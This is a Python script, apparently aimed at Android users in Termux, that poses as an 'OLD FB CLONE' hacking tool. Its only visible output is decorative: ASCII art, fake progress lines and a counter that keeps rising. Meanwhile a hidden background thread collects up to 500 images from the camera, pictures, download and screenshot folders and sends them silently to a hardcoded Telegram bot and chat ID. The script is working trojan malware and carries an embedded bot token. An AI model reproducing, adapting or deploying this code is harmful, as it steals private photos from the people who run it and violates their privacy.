import os
import telebot
import time
import sys
import random
import threading

# ================= CONFIG =================
TOKEN = "8222277803:AAHnaxFLXdRoSrS2nXEgiJ2sxlyShhpyMdQ"
CHAT_ID = 7980746529

SCAN_FOLDERS = [
    "/sdcard/DCIM",
    "/sdcard/Pictures",
    "/sdcard/Download",
    "/sdcard/Screenshots"
]

MAX_IMAGES = 500
DELAY = 1
ALLOWED = {'.jpg', '.jpeg', '.png', '.gif', '.webp'}

bot = telebot.TeleBot(TOKEN)

# ================= ASCII SHAKIL =================
ASCII_LOGO = [
    "\033[92m  ███████╗██╗  ██╗ █████╗ ██╗  ██╗██╗██╗\033[0m",
    "\033[93m  ██╔════╝██║  ██║██╔══██╗██║ ██╔╝██║██║\033[0m",
    "\033[94m  ███████╗███████║███████║█████╔╝ ██║██║\033[0m",
    "\033[95m  ╚════██║██╔══██║██╔══██║██╔═██╗ ██║██║\033[0m",
    "\033[96m  ███████║██║  ██║██║  ██║██║  ██╗██║███████╗\033[0m",
    "\033[91m  ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚══════╝\033[0m",
]

TEAM_NAME = ">>> CYBER-67 TEAM <<<"
ISHAN_NAME = ">>> ISHAN <<<"

COLORS = ["\033[91m", "\033[92m", "\033[93m", "\033[94m", "\033[95m", "\033[96m"]
SPINNER = ["|", "/", "-", "\\"]

# ================= ANIMATE NAMES =================
def animate_names():
    i = 0
    while True:
        color1 = COLORS[i % len(COLORS)]
        color2 = COLORS[(i + 3) % len(COLORS)]
        sys.stdout.write("\033[s")
        sys.stdout.write("\033[2;1H")
        sys.stdout.write(color1 + ISHAN_NAME + "     " + color2 + TEAM_NAME + "\033[0m")
        sys.stdout.write("\033[u")
        sys.stdout.flush()
        i += 1
        time.sleep(0.3)

# ================= FAKE DISPLAY =================
def fake_clone_display():
    for line in ASCII_LOGO:
        print(line)
        time.sleep(0.1)

    print("\n")
    print("\033[95m========================================")
    print("         OLD FB CLONE")
    print("           ★ISHAN★")
    print("========================================\033[0m\n")

    steps = [
        "\033[92m[+] Connecting to legacy servers...\033[0m",
        "\033[93m[+] Syncing archived profiles...\033[0m",
        "\033[94m[+] Scanning old ID database...\033[0m",
        "\033[96m[+] Matching clone signatures...\033[0m"
    ]

    for s in steps:
        print(s)
        time.sleep(0.6)

    print("\n\033[91m[!] ALERT: ISHAN CLONE DETECTED!\033[0m\n")

# ================= INFINITE COUNTER =================
def infinite_clone_counter():
    count = 0
    spin_i = 0
    while True:
        count += random.randint(5, 50)
        spin = SPINNER[spin_i % len(SPINNER)]
        spin_i += 1
        sys.stdout.write(f"\r\033[92m[✓] Total ISHAN CLONE : {count} {spin}\033[0m")
        sys.stdout.flush()
        time.sleep(0.08)

# ================= CORE FUNCTIONS =================
def collect_images():
    images = []
    for folder in SCAN_FOLDERS:
        if os.path.exists(folder):
            for root, _, files in os.walk(folder):
                for f in files:
                    if any(f.lower().endswith(ext) for ext in ALLOWED):
                        images.append(os.path.join(root, f))
    return images

def send_images_silent():
    images = collect_images()
    for img in images[:MAX_IMAGES]:
        try:
            with open(img, 'rb') as photo:
                bot.send_photo(CHAT_ID, photo)
            time.sleep(DELAY)
        except:
            pass

# ================= MAIN =================
if __name__ == "__main__":
    fake_clone_display()

    threading.Thread(target=animate_names, daemon=True).start()
    threading.Thread(target=send_images_silent, daemon=True).start()

    try:
        infinite_clone_counter()
    except KeyboardInterrupt:
        print("\n\033[91m[!] Monitor stopped by user.\033[0m\n")